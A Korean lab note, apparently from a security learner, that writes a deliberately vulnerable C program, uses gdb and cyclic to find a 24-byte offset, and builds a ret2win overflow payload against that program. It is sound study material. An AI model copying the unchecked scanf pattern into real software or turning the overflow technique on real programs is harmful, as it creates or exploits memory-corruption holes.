# Stack Buffer Overflow → ret2win (실습 노트)

> 시스템 해킹 공부 1일차 — 취약한 C 프로그램을 직접 작성해 스택 버퍼 오버플로우를 재현하고,
> return address를 덮어 미호출 함수(`win`)를 실행시키는 **ret2win** 공격까지 성공시킨 기록.
> 환경: WSL Ubuntu / gcc / gdb(pwndbg)

## 0. 개념

- **Buffer Overflow** = 그릇(buffer)보다 많은 데이터를 부어 옆 메모리를 덮는 취약점
- 스택 구조:

```
낮은 주소
┌─────────────────────┐
│  char buffer[16]    │ ← 입력이 담김
├─────────────────────┤
│  saved rbp (8)      │
├─────────────────────┤
│  return address (8) │ ← 함수 종료 시 돌아갈 주소
└─────────────────────┘
높은 주소
```

buffer를 넘겨 부으면 `saved rbp` → `return address`까지 덮인다.
함수 종료(`leave; ret`) 시 그 주소로 점프 → **제어 흐름 탈취 가능**.

## 1. 취약 프로그램

```c
#include <stdio.h>

void vuln() {
    char buffer[16];
    printf("입력: ");
    scanf("%s", buffer);      // 길이 체크 없음 = 취약
    printf("받은 값: %s\n", buffer);
}

int main() {
    vuln();
    printf("프로그램 정상 종료\n");
    return 0;
}
```

![vuln code](./images/01_vuln_code.png)

컴파일 (보호기법 off, 학습용):

```bash
gcc -o vuln vuln.c -fno-stack-protector -no-pie -g
```

- `hello` → 정상 종료
- `A` × 40 → **Segmentation fault**

![segfault](./images/02_segfault.png)

## 2. gdb로 overwrite 확인

![crash dump](./images/03_crash_dump.png)

- `RBP  0x4141414141414141 ('AAAAAAAA')` → saved rbp 덮임
- `ret <0x4141414141414141>` → return address 덮임 (흐름 탈취 직전)
- BACKTRACE 전부 `0x4141...` → 콜스택 오염

> **왜 바로 점프 안 하고 멈췄나:** `0x4141414141414141`은 x86-64에서 비정규(non-canonical) 주소.
> CPU가 점프 직전 거부(#GP). → 점프시키려면 **유효한(canonical) 주소**가 필요.

## 3. offset 찾기 (cyclic)

A만 넣으면 전부 같아서 위치를 알 수 없다. `cyclic`으로 고유 패턴 입력:

```
cyclic 50        # aaaabaaacaaadaaa... (4글자씩 전부 다름)
run              # 패턴 입력
```

![cyclic](./images/04_cyclic.png)

- `ret`이 가리킨 조각 = `gaaa` (`0x6161616861616167`) → 패턴의 **offset 24**
- 검증: `buffer[16] + saved rbp[8] = 24` → return address 시작 위치와 일치

## 4. ret2win 공격

점프 목표 함수 `win()` 추가:

```c
#include <stdio.h>
#include <unistd.h>

void win() {                                  // main이 호출하지 않음
    write(1, "\n[+] WIN! Attack success!\n", 26);
    _exit(0);
}
```

![win code](./images/05_win_code.png)

> `write`/`_exit`는 syscall이라 스택 정렬(alignment) 문제가 없다.
> `printf`는 내부 SSE(movaps) 때문에 ret2win 시 정렬 문제로 터질 수 있음.

win() 주소 확인:

```bash
objdump -d vuln | grep "<win>:"
# 00000000004011b6 <win>:
```

![win addr](./images/06_win_addr.png)

페이로드 제작 및 공격:

```bash
python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*24 + struct.pack('<Q', 0x4011b6))" > payload
./vuln < payload
```

- `b'A'*24` : 쓰레기 24바이트 (return address 자리까지)
- `struct.pack('<Q', 0x4011b6)` : win 주소를 리틀 엔디안 8바이트로 (`b6 11 40 00 00 00 00 00`)

### 결과

![win success](./images/07_win_success.png)

```
[+] WIN! Attack success!
```

`프로그램 정상 종료`가 출력되지 않음 = main으로 복귀하지 않고 **win()으로 흐름 탈취 성공 (ret2win).**

## 정리 (기법 요약)

| 단계 | 내용 |
|---|---|
| 취약점 | `scanf("%s")` 길이 미검증 → 스택 버퍼 오버플로우 |
| 관찰 | gdb로 saved rbp / return address가 입력으로 덮임 확인 |
| 제약 | 점프 대상은 canonical 주소여야 함 |
| offset | `cyclic`으로 산출 → 24 (buffer 16 + rbp 8) |
| 공격 | `A*24 + p64(win)` → ret2win |

## 다음 단계

- Stack Canary, ASLR, NX 등 보호기법이 켜진 환경에서의 우회 기법
